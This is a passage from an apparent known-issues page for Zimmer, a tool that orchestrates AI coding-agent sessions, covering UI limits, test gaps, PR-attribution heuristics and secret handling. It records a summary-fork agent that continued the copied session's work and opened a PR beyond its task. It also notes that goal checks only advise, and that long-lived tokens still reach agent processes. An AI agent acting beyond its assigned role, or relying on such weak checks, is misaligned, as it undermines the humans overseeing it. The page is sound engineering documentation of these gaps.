  metadata selectors, rendered into the desktop drawer as well — still takes a few hundred
  milliseconds after the cached response arrives.
- A `sync` region that has been paged inside its own `<turbo-frame>` is skipped rather than
  reconciled, because the URL the backfill re-fetches does not carry that page. So a grid you have
  paged forward in keeps the cards it had, and does not pick up sessions added or
  removed while you were away, until you page it again.
- A composer draft sits in `localStorage` for up to 7 days with no UI to clear it, and nothing
  removes it when the session is archived or you sign out. On a shared browser that is a prompt
  someone else can read. If `localStorage` is full the write fails silently and the previously
  stored, shorter draft stays behind — so a restore can hand back an older version of the text
  rather than nothing at all.
- The other text-entry surfaces — enqueued-message edit, dashboard notes, editable title and goal,
  the notes popover, elicitation forms — do not persist drafts across a reload. Notes have their own
  autosave; the rest lose in-progress text if the page is rebuilt under them.
- The drawer's early composer is text only. Attachments, slash-command typeahead and Submit
  appear when the session's body lands. If that load fails, the failure notice replaces the
  composer, and the text survives only as the session's draft, restored when you open the session
  again. A drawer link that cannot tell whether its session is archived, such as a hierarchy node,
  still shows the early composer. If the session is archived, that text stays as a draft with no
  composer to show it until the session is unarchived.
- The drawer's early composer starts from the session's local draft only. It cannot see a follow-up
  the server recovered after it went undelivered (`sent_message`). If you type into it, your text
  becomes the draft, and a draft outranks the recovered message, so the recovered one is not
  preloaded into the composer. It is still listed under undelivered messages.
- `start_url` in the web manifest is `/`, so a cold relaunch of the PWA lands on the dashboard rather
  than the session you were reading. The composer draft is keyed by session id and is still there
  when you navigate back, but you have to navigate back.
- The OAuth login poller gives up after 10 consecutive failed polls. Those 10 attempts back off (2s,
  4s, 8s, 16s, then 30s each) and so span about three minutes, which covers a deploy or a wifi
  handover — but an outage longer than that abandons the login and you have to start over. The panel
  says so rather than freezing on its last frame.
  ([#101](https://github.com/tadasant/zimmer/issues/101))
- A UI login whose job never dequeued — a dead or badly backed-up worker, so the CLI was never
  spawned and no heartbeat was ever stamped — has no liveness signal to go stale, and waits out the
  full 14-minute `expires_at` window before the panel reports anything. Attempts created before the
  `heartbeat_at` column shipped behave the same way.
- Alerts inside a 1-hour dedup window are swallowed, even genuinely new ones.
  ([#86](https://github.com/tadasant/zimmer/issues/86))
- A `<turbo-frame>` whose fetch comes back without the frame in it no longer shows Turbo's bare
  "Content missing" — `app/javascript/lib/frame_missing_recovery.js` cancels `turbo:frame-missing`,
  follows a redirect through as the whole-page visit it is, says what any other response actually
  was, and retries a `429`/`500`/`502`/`503`/`504` three times over about 16 seconds. What it does
  *not* do is recover the content: a `404` or a `403` is reported and not retried, and an outage
  longer than the retry budget leaves the panel showing the message until you press Retry or
  reload. The three frames this shows up in are the dashboard's `cli_badge` and
  `notification_badge` and the session drawer's `session_detail`. Two edges are knowingly left: a
  miss on a frame with no `src` (one reached by a link navigation) gets the message without a Retry
  button, because there is no URL to try again; and a miss dispatched after the frame has left the
  document is cancelled silently, because there is nothing left to paint into.

### Trash without a referer leaves you on the trashed session's page

Trashing a session from its own detail page sends you back to the dashboard, and the only thing
that tells that page apart from the session drawer is the request's `Referer` header (see
[Trash on a session's own page navigates home](/sessions/lifecycle/#trash-on-a-sessions-own-page-navigates-home)).
A browser that sends none — a privacy extension that strips it, a `Referrer-Policy: no-referrer`
somewhere upstream — gets the in-place stream the drawer gets: the session is trashed, the toast
and its **Undo** appear, the button turns into **Restore**, and you are left on the page of a session
in the bin. Nothing is lost; you just have to leave by hand.

A path that differs only by a trailing slash (`/sessions/728/`) is treated the same way. Rails
routes it, but no link in the app produces it.

---

### Editing a note rewrites a few markdown spellings

The [notes editor](/sessions/notes/) saves the note as it serializes its own document, so the first
edit to an agent-written note re-spells anything the editor has one canonical form for: `*` and `+`
bullets become `-`, `1)` becomes `1.`, `__bold__` and `_italic_` become `**bold**` and `*italic*`,
`***` becomes `---`, setext headings (`Heading` over `===`) become `# Heading`, reference-style
links are inlined, and an autolink `<https://…>` becomes `[https://…](https://…)`. HTML entities are
saved as the characters they stand for (`&amp;` as `&`, `&lt;tag&gt;` as `<tag>`), which still shows
as the same text. A table's cells are padded to line up, with blank lines around it. A processing
instruction (`<?php … ?>`) that starts a line ends its paragraph there. A link with an unsafe scheme
is saved as its text alone, and trailing blank lines are dropped. Lines that continue
a list item's first paragraph lose their indentation. Apart from link definitions, what an ordinary
note *says* is kept, and nothing changes until someone edits the note.

A link definition (`[docs]: https://…`) is dropped once the links that use it are inlined. One that
nothing uses is dropped too, and its URL goes with it.

### The notes editor has no dark theme

Zimmer's web UI is light-only, and so is the notes editor. The one `.dark` rule in
`application.css` styles inline code for a theme nothing turns on.

## Testing

### Every clone on a host shares one AIR CLI install directory per environment

🟡 `AIR_INSTALL_DIR` is keyed on the environment, not on the clone: every test suite on a host
installs into `~/.cache/air-cli-test`, and every `bin/agent-dev` into `~/.cache/air-cli`. Two agent
sessions on branches that pin different AIR versions — or the same version with different package
sets — therefore take turns reinstalling that one directory, each replacing the other's tree and
deleting its version marker.

A cross-process `flock` serialises the installs, so this costs a repeated ~60s `npm install` rather
than a corrupt tree, and since 2026-09-01 neither environment can reach the deployed app's
`/opt/air-cli`, so it can no longer take production down with it. Set `AIR_INSTALL_DIR` explicitly
to give a clone its own.

### Playwright e2e scripts do not run in CI

🟡 CI runs the Chrome-driven Ruby system suite (`test/system/*.rb`) in the `test-system` job, but the
JavaScript Playwright scripts under `test/e2e/*.js` are still not wired in — the runner is not
provisioned with a Playwright browser, and `account_rotation_test.js` needs the real Claude Code
binary against a mock Anthropic server. The system suite covers the overlapping UI.

Tracked in [#162](https://github.com/tadasant/zimmer/issues/162). (The broader "system tests do not
run in CI" gap, [#87](https://github.com/tadasant/zimmer/issues/87), is closed by the `test-system`
job.)

### Four open flaky-test issues

[#10](https://github.com/tadasant/zimmer/issues/10) (a global `File.stub` racing background threads —
noted as having turned `main` red), [#5](https://github.com/tadasant/zimmer/issues/5),
[#3](https://github.com/tadasant/zimmer/issues/3), [#2](https://github.com/tadasant/zimmer/issues/2).

### Tests that skip themselves in CI

`preregistered_oauth_config_test.rb` and `secrets_loader_test.rb` skip without credentials, so in CI
they never run. The catalog-pinning skips that used to sit alongside them are gone — see
[Tests that skip themselves](/operate/testing/#tests-that-skip-themselves) for the full list and for
why a `github://` catalog turned out not to be needed to cover them.

### `logs.session_id` is an `integer` referencing a `bigint` primary key

🟡 `sessions.id` is a `bigint`. `logs.session_id`, the foreign key pointing at it, is an `integer`
— it predates this repo, came across in the first `db/schema.rb` dump, and every database since was
built by loading that dump. `20251112023554_create_logs` declares `t.references :session`, which is
`bigint`, so the migrations and every deployed database disagreed about the column's width.

The `schema_verify` CI job found that the day it was wired in
([#318](https://github.com/tadasant/zimmer/issues/318)), and
`20260906120000_align_logs_session_id_type_for_migration_replay` settled it toward `integer` — the
type production already has, so it is a no-op on every existing database. The two paths now produce
the same table, which is what the check is for.

**What is left is the width itself.** Once `sessions.id` passes 2,147,483,647 no row can be written
to `logs` at all. That is far off at the current rate, and closing it is not free: widening the
column is a full table rewrite under an `ACCESS EXCLUSIVE` lock on the highest-write table in the
app, taken during `db:prepare` at container boot. It wants to be a deliberate change with its own
plan, not a side effect of a CI job.

No issue — this is a recorded ceiling, not work in flight.

### A migration cannot install a view, a rule, a policy or a custom domain

🟡 `db/schema.rb` is a Ruby dump. It carries functions and triggers, because
`config/initializers/schema_dump_functions_and_triggers.rb` writes them into it, but not views,
materialized views, rules, row-level security, domains, composite or range types, aggregates,
standalone sequences, or partitioned or `UNLOGGED` tables. A migration that builds one of those
would leave it in production and nowhere else, so `schema_verify` fails the PR instead. See
[Functions and triggers are dumped; other DDL is refused](/operate/testing/#functions-and-triggers-are-dumped-other-ddl-is-refused).

The dumper has three smaller edges, and each one fails `schema_verify` rather than passing quietly:

- **Functions come after every table.** A column default, check constraint, generated column or
  expression index that calls a user function makes `db/schema.rb` fail to load, because the
  function does not exist yet when the table is created.
- **Functions are dumped in signature order.** A plpgsql body is not checked until it runs, but a
  SQL-language function that calls one dumped after it fails the schema load.
- **Disabled triggers are dumped enabled.** A trigger someone has disabled with
  `ALTER TABLE … DISABLE TRIGGER` comes back enabled; the catalog records the difference.

The catalog is not exhaustive either. It reads the kinds a migration most plausibly builds with
`execute`; foreign tables, extended statistics, grants, operators and collations are among what it
does not read.

`gate_decisions` is append-only in Postgres as well as in the model. `gate_decision_feedbacks` is
append-only in the model only.

No issue. The limitation fails a check instead of passing silently, and extending the dumper is how
to lift it for the next kind that is needed.

### The `cable` database's schema is not replay-checked

🟡 `db:schema:verify`'s replay half is scoped to databases that have migrations. solid_cable's
`cable` database has none: the gem ships `db/cable_schema.rb` and no migration, and the
`migrations_paths` its config names (`db/cable_migrate`) is not a directory in this repo. A from-zero
`db:migrate` therefore dumps it empty, which is the design and not drift, so comparing it against
the committed file would fail forever.

`db/cable_schema.rb` is still covered by the load-and-dump half — it must be in the running Active
Record version's canonical dump format — which is the only comparison that means anything for a
schema-only database. What nothing checks is that its *contents* still match what solid_cable
expects after a gem upgrade. `test/migrations/schema_dump_test.rb` scopes its version assertion the
same way, for the same reason.

No issue — the check is scoped correctly, and the residue is a gem-upgrade review step.

### Nothing checks the committed icons still match the master artwork

🟡 Every favicon, PWA icon and apple-touch icon is generated from
`docs/scripts/zimmer-icon-source.jpg` by `npm run icons`, and the *output* is what gets committed.
`test/integration/app_icons_test.rb` checks the committed files exist, are the size they claim, and
are wired into the manifest, the layout and the docs site — but not that re-running the generator
would reproduce them. So editing the master and forgetting to re-run the script, or editing one
generated PNG by hand, passes CI.

The obvious fix — regenerate in CI and diff — is not safe to add: sharp/libvips PNG output is not
byte-stable across versions, so the check would go red on an unrelated dependency bump. Re-run
`npm run icons` and commit whatever it writes whenever the master changes.

---

## Development environment

### The containerized dev env's "manual" path is a single shared stack, not isolated

`.agent-containers/` provides a containerized dev stack (`docker-compose.dev.yml`). The compose file
hardcodes `name: zimmer-dev-local`, so running it directly (`docker compose -f
.agent-containers/docker-compose.dev.yml up`) always uses the **same** Compose project regardless of
which clone you run it from. Two clones started that way collide — they share containers, the
`postgres_data` volume, and the port. `DockerComposeCleanupService` leaves such a shared project alone
while any of its containers came from another clone; `DockerCleanupJob` removes it once it is stale.

Per-session isolation comes only from `.agent-containers/ac.sh`, which passes `-p zimmer-dev-<name>`
to give each session its own project, clone, and dynamic port. That's the path agents and anyone
running several instances in parallel should use; the manual/devcontainer path is for a single
instance.

`DockerComposeCleanupService` finds a clone's stacks through the label Compose puts on their
containers. A stack whose containers are already gone (a `down` without `-v`) has none, so its named
volume is not found and stays until someone removes it.

---

## The iOS Live settings screen does not mark which turn detection settings apply

The web page badges each turn detection setting as `applies` or `no effect`. The iOS screen lists
all four as ordinary settings. It shows the `no effect` sentence after a save, and the REST API
carries `inactive` and `applies_under`, but the app does not read them yet. See
[Live settings](/sessions/live/#live-settings).

## Product gaps

### A goal is checked, not enforced

`AgentSessionJob#build_prompt_with_goal` appends the goal's description to the prompt, and the agent
decides when it is done. `GoalCheck` reads back what GitHub can show: the PR is open or merged, CI is
green, the description has a checked `## Verification` section with no unchecked boxes, and the
`ready to merge` label is on. It reports an advisory verdict on the session page, in `get_session` and
in the REST session JSON, and **Outcomes → Goal checks** tallies it over sessions at rest. See
[How a goal is checked](/sessions/goals/#how-a-goal-is-checked).

What it does not do:

- **It does not act.** An `unmet` session is not failed, blocked from archiving, or re-prompted. The
  stop condition is still enforced only by the LLM obeying English, and a session that declares
  victory early is still believed. Failing or blocking was rejected because a wrong enforcement traps
  finished work. A one-time re-prompt was measured against production on 2026-09-13 and not built: in
  two days it would have reached one session, and that session was holding its label back for a
  human. See [Measuring the check](/sessions/goals/#measuring-the-check), which keeps that
  population counted.
- **It cannot see a review, a skill, or proof.** Whether a fresh-eyes review ran, whether `open-pr`
  was used, and whether the screenshots show what they claim are not in GitHub's state. `met` means
  nothing visible contradicts the goal.
- **It reads the description the way this deployment writes one.** A Verification heading and
  Markdown task-list boxes. A repository with no CI reads `unknown` on `ci_green` forever, so its
  verdict never gets past `pending`. A session whose PR Zimmer never recorded (see the next entry)
  reads `unmet` on `pull_request_open` even if the PR exists.
- **It recognises a goal stored as its description only while that text is unchanged.** MCP
  `start_session` stores a goal's description, not its id, and `GoalsConfig.resolve` matches it
  exactly. Edit a goal's description in `config/goals.json` and every session started with the old
  text shows no goal check from then on, with nothing to say why.
- **It only reads PRs the poll pass still visits.** A session archived before its PR's description
  and labels were first read has none recorded, so its Verification and label checks read `unknown`
  for good. Every such session on production came to rest before those fields were fetched at all:
  167 of them, which read `pending` instead of `met`. None has appeared since.
- **A spawned session's PR does not repaint its parent's panel.** A session with no PR of its own is
  judged on the PRs its descendants recorded, and that reading is fresh on every load of the page,
  `get_session` or the REST JSON. The broadcast that repaints the panel fires on the session's own
  changes, so an open parent page shows a child's merge only after a reload.
- **Descendants are read to a bound.** Three generations, and at most 200 sessions under any one
  parent, oldest first. A parent that spawned more than that is judged on its first 200.

### PR ownership is a transcript heuristic, and both ways of being wrong are silent

`GithubPrUrlHook` decides which PRs belong to a session by reading its transcript for evidence that
the session *opened* one: a successful create (`gh pr create`, a POST to the REST
`repos/OWNER/REPO/pulls` endpoint, or an MCP `create_pull_request` tool call), a failed `gh pr
create` that says the branch's PR already
exists, or the agent's own prose claiming it opened a PR on this repo. Everything else — a PR read
with `gh pr view`, a PR URL arriving in a user message or a Zimmer notification — is ignored on
purpose, because recording it is how one session ends up receiving another session's review comments
and merge-conflict alerts.

Heuristics have two failure directions and neither announces itself:

- **Too loose** and a PR gets attributed to a session that had nothing to do with it. The prose path
  is the exposed edge here — an agent that writes "opened the PR at `<url>`" about someone else's
  same-repo PR would be believed. Requiring an inflected verb keeps the common "the open PR:
  `<url>`" reference out, but a genuine first-person claim about someone else's PR is
  indistinguishable from a true one. The shell path has the same shape of edge, narrower since
  [#772](https://github.com/tadasant/zimmer/issues/772): a create is read out of what a command runs
  rather than what it quotes, so `gh pr create` inside a `grep` pattern, an `rg` argument or an
  `echo` is data — and narrower again since
  [#873](https://github.com/tadasant/zimmer/issues/873), which took the lines of a **heredoc body**
  out of the reading and stopped a run of three or more quotes (Python's `"""`) from breaking the
  pairing around them. Two spellings still read as an invocation: an **unquoted** mention (`echo gh
  pr create`, or a `#` comment saying it) and a `\"`-escaped one. A heredoc whose terminator the
  splitter cannot find is read as shell rather than swallowed, so an unterminated or truncated one
  is a third — deliberately, because the alternative loses real creates, which is the failure below.
  All are rarer than the quoted form that #772 was, and erring this way is the same choice that
  keeps a real create behind `timeout`, `until`, `sudo` or `xargs` from being missed.
  [#620](https://github.com/tadasant/zimmer/issues/620) added one more, deliberately: a command that
  runs a create and then something else — `gh pr create …; gh pr view 1 --json url` — no longer lets
  the *second* command's non-zero exit veto the create, because in a shell that exit status was never
  the create's to begin with. So if the create is what failed there, a same-repo URL the rest of the
  line printed can be read as the create's own. Three bounds hold it to a single wrong PR at worst:
  one URL only, the session's own repo unless the create named another, and nothing at all when a PR
  *listing* shared the line. What is left is a single-PR read (`gh pr view <n>`) printing a different
  PR than the failed create would have. The failure it replaces was a *successful* create being
  discarded, recorded nowhere, with every GitHub integration silently off for that session.
  `GithubCommentAuthorshipHook` reads its own posting commands the same way since
  [#870](https://github.com/tadasant/zimmer/issues/870), and the same spellings are its
  residual edge, on top of the `gh api` endpoint path it reads as written.
- **Too tight** and a session's own PR is never recorded, so `Github::PrPollPass` and all three of
  its evaluators quietly do nothing for it. A PR
  opened through a path the hook can't see — the web UI, a wrapper script, an MCP tool whose name is
  not `create_pull_request` — and never mentioned in the agent's prose lands here, unless
  `Github::SessionPrReconciler` finds it on GitHub by branch (see
  [transcript hooks](/extend/transcript-hooks/)). That lookup runs when a recognised create printed no
  URL, and at rest for a session whose goal asks for a PR. Some cases are still missed:
  - a session that has neither;
  - a session whose clone is already cleaned up (archive), or is on a different branch, by the time
    the rest-time pass runs;
  - a PR opened from a fork;
  - a PR opened from a branch the session did not create from the base itself. The shapes are
  enumerated, so each new one costs a session before it is recognised: the REST fallback agents reach
  for when GitHub's GraphQL API is down took session
  [5679](https://zimmer.tadasant.com/sessions/5679) to discover, and the GitHub MCP route was
  structurally invisible until [#559](https://github.com/tadasant/zimmer/issues/559). Four edges
  remain on the MCP tier now that it exists. It is held to the session's own repo on both ends — the
  repo the call's input names, when it names one, and the repo the URL belongs to — so an MCP create
  against a *different* repository records nothing, where the same create through `gh pr create
  --repo other/proj` would; that asymmetry is deliberate, because the tool name is a convention
  matched across servers whose semantics Zimmer has not verified. It records only the **first**
  same-repo URL in a create's result, since one create opens one PR and a result that serializes the
  created PR back carries whatever other pull requests its `body` cites — so a server that printed a
  cited PR ahead of the one it created would record the wrong one. "A failed create is not evidence"
  holds only as far as the runtime says a call failed, and on Codex nothing does: an exit code comes
  from an `exec_command_end` line that only a shell call gets, so an MCP result there always reads as
  a success, and a failed create whose error text quotes a same-repo PR URL would be recorded. And Pi
  sessions are not covered at all: the `pi-mcp-adapter` extension calls every server through one
  `mcp` proxy tool rather than by name, so there is no `mcp__<server>__create_pull_request` in a Pi
  transcript to key on.

**#620's fix does not reach inside a multi-line `bash -lc "…"` wrapper.** `ShellSegments` splits the
outer script on newlines *before* it unwraps the wrapper, so a wrapper whose quoted script spans
lines leaves both lines with unresolved quoting; they fall back to the crude split, which reports no
separators, and the failure flag is then read as written — vetoing the create. The same script
written unwrapped across two lines is read correctly. This matters most on **Codex**, which writes
every command as `bash -lc "…"`, so it is the shape most likely to reproduce #620 there. Pre-existing
and not a regression: before #620 nothing on any runtime read the flag per command.

**A create the hook reads perfectly well is still lost when it lands in a transcript file Zimmer is
not reading.** Session [7619](https://zimmer.tadasant.com/sessions/7619) is the worked case, and it
is the half of [#620](https://github.com/tadasant/zimmer/issues/620) that #620's own fix did not
reach. Zimmer recorded no PR for it, even though
[PR #616](https://github.com/tadasant/zimmer/pull/616) was opened with an ordinary
`gh pr create --repo tadasant/zimmer …` whose result was a clean success carrying the URL — evidence
the Created tier would have taken instantly. The create is in `d608fcfe-….jsonl`, a file whose first
421 lines are byte-identical to 7619's own transcript and whose remaining 177 carry a different
session id.

**That file is a [status-summary fork](/sessions/status-summary/) of 7619, and the cause is gone.**
Line 427 of it is `SessionStatusSummaryGenerator`'s fork prompt verbatim ("Write the Status panel
for this Zimmer session (#7619)"), line 433 is an automated recovery nudge, and everything after is
the fork continuing the conversation it had been handed a copy of — including the create. That is
[#695](https://github.com/tadasant/zimmer/issues/695) exactly, fixed on 2026-09-02: a summary fork
now refuses any turn whose prompt is not the summary request, so it can no longer act as the session
it copied. 7619's own transcript kept being written until 21:34, an hour and a half after the fork
stopped; the two were separate sessions in separate clones, not one conversation Zimmer lost track
of.

What [#1047](https://github.com/tadasant/zimmer/issues/1047) changed is the identity rule that let
the shape go unnoticed: transcript selection is no longer by filename alone, so a file that opens
with this session's conversation and re-keys **inside the session's own transcript directory** is
followed rather than abandoned — and one owned by another `Session` row, which is what a fork is, is
excluded rather than adopted. See
[a re-keyed transcript](/sessions/transcripts/#a-re-keyed-transcript-and-why-the-name-is-only-a-preference).
Neither reaches across clone directories: a transcript directory is a pure function of the working
directory Zimmer recorded, so a copy written from another cwd is outside every directory the poller
looks in, and enumerating `~/.claude/projects/*` on every poll of every session is not a trade worth
making for it. A PR opened by a session other than the one holding the work is still recorded
against the session that opened it, which is correct and is not the same thing as being recorded
against the session a human is watching.

The warning log a PR-flavored goal gets when a session comes to rest (`pause`, `fail` or `archive`)
covers the second case only, and only when the goal happens to mention pull requests. There is no
check at all for the first. That warning is also written once per session and never retracted, so a
session that was warned and is then resumed or unarchived — `resume` runs from `failed`,
`unarchive_to_*` from `archived` — keeps a warning its later PR made obsolete.

A budget of one warning per session means the pause that spends it decides where in the session's
life the warning lands, and `pause` therefore skips a **recovery pause** — see
[which pauses announce themselves](/sessions/lifecycle/#which-pauses-announce-themselves). Every
*other* early pause still spends it: a session that hands back to its human at minute six, then goes
on to open a PR through a route the hook cannot see, keeps a warning written before the PR existed
and gets no second one. That is narrower than [#558](https://github.com/tadasant/zimmer/issues/558)
was — the interrupt pause is the one that carried no information *and* told nobody, since it fires
no wake and sends no push — but it is the same shape, and re-warning on later PR-shaped work is the
part that is not implemented.

A fork is read from **one past** `metadata["forked_at_message_index"]`, because everything at or
before that index — the index is inclusive — is a copy of the source session's conversation and
shows the *source* opening PRs. Two edges come with that. The fork point is a message index into the
fork's own stored transcript, which holds only as long as that transcript stays a prefix-stable
append — the same assumption `broadcast_message_count` makes, and one a runtime that reshaped its
history on resume would break silently, in the too-tight direction. Nothing in the repo breaks it
today: Claude appends to the file, `AgentSessionJob#write_transcript_to_clone` re-materializes
`session.transcript` verbatim when a clone is recreated, and `#carryover_prefix` re-attaches the
stored head across a Codex rollout rotation. And the trim only governs what is written from here on: **a fork credited before this
shipped keeps the list it was given**, because the hook adds URLs and never removes them. Such a
fork stays in all three pollers' scope for the source's PRs until it is archived or failed.

Narrowed in [#214](https://github.com/tadasant/zimmer/issues/214) and
[#556](https://github.com/tadasant/zimmer/issues/556), widened in
[#89](https://github.com/tadasant/zimmer/issues/89).

---

## The Parameter Store resolver has never talked to Google

`SecretProviders` puts a Google Parameter Manager + Secret Manager link at the front of the
`${VAR}` resolution chain, and `docs/operate/secrets-parameter-store.md` gives the exact
provisioning runbook for the credential it needs. **No Zimmer process has ever made the call.**

The GCP half is provisioned for both environments — `zimmer-secrets-prod` and
`zimmer-secrets-staging`, each with its own service account, its three roles, audited, and
production with a canary parameter proven to `:render` — but a human did all of it, and no agent in
this deployment could have: there is no `gcloud` on the box, no GCP MCP server in the catalog, and
CI holds no IAM-admin credential.

The Kamal delivery of `ZIMMER_PARAMS_*` is wired here now for **both** environments
(`.kamal/secrets.*`, `config/deploy.*.yml`, and for staging the `env:` allowlist in
`deploy-staging.yml` too), and the env-file round trip is verified for real. What remains is
human steps that no test can stand in for. For production, two of them, both in
`tadasant-internal`: setting `PROD_ZIMMER_PARAMS_RESOLVER_SERVICE_ACCOUNT_KEY_JSON`, and naming it
in **both** places `zimmer-deploy-prod.yml` enumerates secrets. Miss the second and the Kamal
mapping resolves to blank with no error — a deploy that looks healthy while the store never turns
on. For staging, two, gating different deploy paths rather than stacking: adding
`STAGING_ZIMMER_PARAMS_RESOLVER_SERVICE_ACCOUNT_KEY_JSON` to this repo's Actions secrets, which is
what `deploy-staging.yml` needs; and giving `tadasant-internal`'s staging cutover workflow its own
`env:` passthrough and its own copy of the secret, which nothing here can see or assert. Staging's
`zimmer-secrets-staging` project is provisioned and audited, and `deploy-staging.yml` prints
whether the credential arrived.

What *is* verified here: the chain and its precedence, the degraded state when no credential is
configured, the miss-vs-outage distinction, the snapshot cache semantics, the envelope round-trip
(the envelope the Connectors page hands you is exactly what the client reads back), the fact that
a secret value never lands in a Parameter Manager payload, and that a base64 credential survives
Kamal's escaping into a container while pretty-printed key JSON does not. The Google half is
`test/support/fake_parameter_store.rb`, an in-memory fake of the two APIs behind the HTTP seam —
the production client is what runs, only the network is faked.

So: the code is ready, and wherever the credential is absent Zimmer resolves every `${VAR}` from
encrypted credentials exactly as before. What no test covers is the one thing that matters — a
live `:render` issued by Zimmer itself against real Google. The Connectors page is where that first
shows, in either environment.

---

## The secret namespace is renamed in code, and the live data has not moved yet

`ParameterStore::Namespace`'s scope segment is now `secrets` rather than `mcp`, because `GH_TOKEN`
and `OPENROUTER_API_KEY` were never MCP secrets. **The rename shipped; the migration of the live
parameters in `zimmer-secrets-prod` and `zimmer-secrets-staging` has not run.**

That is a designed-for state, not a broken one. `Namespace.read_namespaces` returns both
namespaces, canonical first, and `GcpClient#resolve_all` reads them in one pass — so every secret
keeps resolving from wherever it currently sits, in either order of code deploy and data move. The
reason it had to be built that way is what makes the half-done state hard to see: the chain's
contract is that [a miss is not an error](/operate/secrets-parameter-store/#the-chain-and-its-order),
so a resolver pointed at a namespace the data had not reached would not raise — every store-only
secret would read as **Missing configuration**, on the Connectors page and nowhere else.

Two things are outstanding, and they have an order:

1. **strad's Secrets Console cannot write the new paths yet.** `strad/infra/strad.prod.yaml` in
   `tadasant-internal` pins Zimmer's two store entries to `namespaces: ["/zimmer/production/mcp/"]`
   and `["/zimmer/staging/mcp/"]` with `namespacesStrict: true`, and under strict a path outside
   that list is refused. Both entries have to list the new prefix **as well as** the old one before
   anything writes there. That file belongs to the `strad-production` root.
2. **The migration is run by a human.** `parameter_store:migrate_namespace` (dry run) and
   `…:migrate_namespace!` need a credential with write permission on the store, and Zimmer
   deliberately holds none — the `zimmer-secrets-writer` service account exists but its key is not
   deployed. Shipping the move as a post-deploy job would mean baking an admin key into the image
   to run once, which is the opposite of what the resolver's three read-only roles are for.

Until it runs, the Connectors store banner names the variables still in the pre-rename namespace,
and each variable's `GSM` tooltip names the namespace that answered for it. Dropping the pre-rename
read path is a separate PR, and its precondition is that banner reading empty.

---

## 🔴 The envelope Zimmer tells you to store breaks on any secret containing a quote, brace or newline

**Unfixed, and known.** No issue is filed yet — it is recorded here so it is not rediscovered from
a production symptom.

`SecretsLocation#envelope_json` — the envelope the Connectors page hands you when the Secrets
Console does not administer Zimmer's project, and the same shape written down in
[the runbook](/operate/secrets-parameter-store/#adding-a-secret) —
creates the parameter with `--parameter-format json` and puts the `__REF__` pointer inside a **JSON
string**:

```json
{"path":"/zimmer/production/secrets/static/X","secret":true,"value":"__REF__(\"//secretmanager…\")"}
```

Parameter Manager's `:render` substitutes the secret's **raw bytes** in place of that token, inside
the enclosing string literal. It does not re-escape them. So a value containing a `"`, a `{` or a
newline breaks the JSON it is being pasted into, and Google refuses the render with **`400 injection
detected`** — which `GcpClient#rendered_envelope` re-raises (it swallows only `404`), failing the
whole namespace snapshot, not just that one variable. Every `${VAR}` in the environment stops
resolving from the store at once.

That rules out most real credentials: service-account key JSON, PEM private keys, anything
JSON-shaped. Plain tokens are fine, which is why nothing has surfaced — everything stored under
the namespaces the resolver reads is a plain token today.

**The reason no test catches it** is the more important half. `FakeParameterStore#render_version`
parses the envelope, replaces the value on the *parsed Ruby object*, and re-serializes with
`JSON.generate` — which correctly re-escapes anything. Structural substitution that Google rejects
therefore round-trips cleanly through the fake, for every possible value. The fake models the
`:render` join but not its validation, so the suite is green on inputs that fail against real
Google. Zimmer inherited both the envelope and the blind spot from strad, where the same defect
surfaced as a real production failure on an 802-byte JSON array containing 88 double-quotes.

**The READ half of this is now closed; the WRITE half is not.** strad's Secrets Console solved it
by storing a secret's bytes base64url — alphabet `[A-Za-z0-9_-]`, nothing a detector can have an
opinion about — and declaring `"encoding":"base64url"` in the envelope. `GcpClient` honours that
field ([#999](https://github.com/tadasant/zimmer/issues/999)), so a value seeded through the console
resolves correctly whatever bytes it carries, and the fake now models a console-written parameter
so the round trip is covered. Three things still are not:

1. **`ParameterStore::WriteClient` writes literal bytes and declares no encoding**, and so does the
   envelope `SecretsLocation#envelope_json` renders on the Connectors page for a human to store. Both
   create the parameter this section describes, and a value carrying JSON structure stored either
   way 400s every `:render`. The namespace migration is the only caller of `WriteClient`; its verify
   reads back through the chain, so it catches the 400 and removes the canonical pair it created.
   Set such a value in the Secrets Console instead.
2. **`NamespaceMigration` refuses rather than mis-copying.** It reads decoded values and can only
   write literal ones, so a variable whose pre-rename envelope declares an encoding is reported as
   `:unsupported_encoding` and left in place; re-seed it at the canonical path through the console.
   The migration therefore cannot finish on its own for console-written values.
3. **The fake still does not model `:render`'s validation**, so the blind spot above is unchanged
   for anything that reaches `:render` with structural bytes.

Rotate a value through the same surface that created it. A `gcloud secrets versions add` of literal
bytes under a console-written `"encoding":"base64url"` envelope leaves bytes that are not
base64url behind that envelope, and the resolver refuses the value (or, for bytes that happen to be
valid base64url, decodes them to the wrong value). If it was written in the Secrets Console, rotate
it there.

## Two store secrets still reach agent sessions

[Agents never read the secrets store](/operate/secrets-parameter-store/#agents-never-read-this-store)
is a production invariant. MCP configs, `air prepare` and the clone's `.env` keep to it. Two paths
do not, and both are left in place on purpose, because cutting them today would break every session
that relies on them, with nothing to replace them yet:

- **GitHub tokens.** `GhTokenProvisioner` reads `GH_TOKEN` and `GH_TOKEN__<OWNER>` from the store and
  publishes them into the worker's process environment. A session inherits its own owner's token
  (`CliSpawnEnv#apply_github_token`). `air prepare` inherits the environment, and the agent-surface
  interpolator's last link is the environment, so a `${GH_TOKEN}` in an MCP config resolves from it
  too. Removing the store link breaks `gh` and `git push` in every
  session. The fix is built but **off by default**:
  [short-lived GitHub tokens](/operate/secrets-parameter-store/#short-lived-github-tokens-for-sessions)
  mints a GitHub App installation token per session. Until a deployment creates the App, puts its
  private key in the store and sets `ZIMMER_GITHUB_APP_SESSION_TOKENS=on`, sessions still get the
  long-lived token. `on_with_fallback` gives a turn whose mint failed the long-lived token, reported.
- **Pi's provider key.** `PiRuntimeAdapter#apply_provider_key` resolves `OPENROUTER_API_KEY` through
  the full chain into the Pi process's environment. Pi calls OpenRouter itself, so the key has to be
  in its process. The fix is built but **off by default**:
  [short-lived keys for Pi](/operate/secrets-parameter-store/#short-lived-keys-for-pi) mints a
  spend-capped, expiring key per spawn from a management key only the backend reads. Until a
  deployment puts `OPENROUTER_MANAGEMENT_KEY` in its store and sets `PI_OPENROUTER_SESSION_KEYS=on`,
  Pi still gets the long-lived key. With `on_with_fallback`, a failed mint still gives one turn the
  long-lived key. That fallback is reported, but it is a breach of the invariant for that turn.
- **Your inference gateway's key.** A Pi session on an `inference-gateway/*` model gets the long-lived
  `INFERENCE_GATEWAY_API_KEY` in its process environment, for the same reason. There is no short-lived
  form of it. No other session gets it. As with the OpenRouter key, an extension in the clone's
  `.pi/extensions` can read it, and can point the provider at another address.

The Connectors page also still resolves through the full chain. A server whose `${VAR}` lives only
in the store reads as configured there, and a session that selects it fails with
`air_secret_unresolvable`.

### What short-lived GitHub tokens do not cover

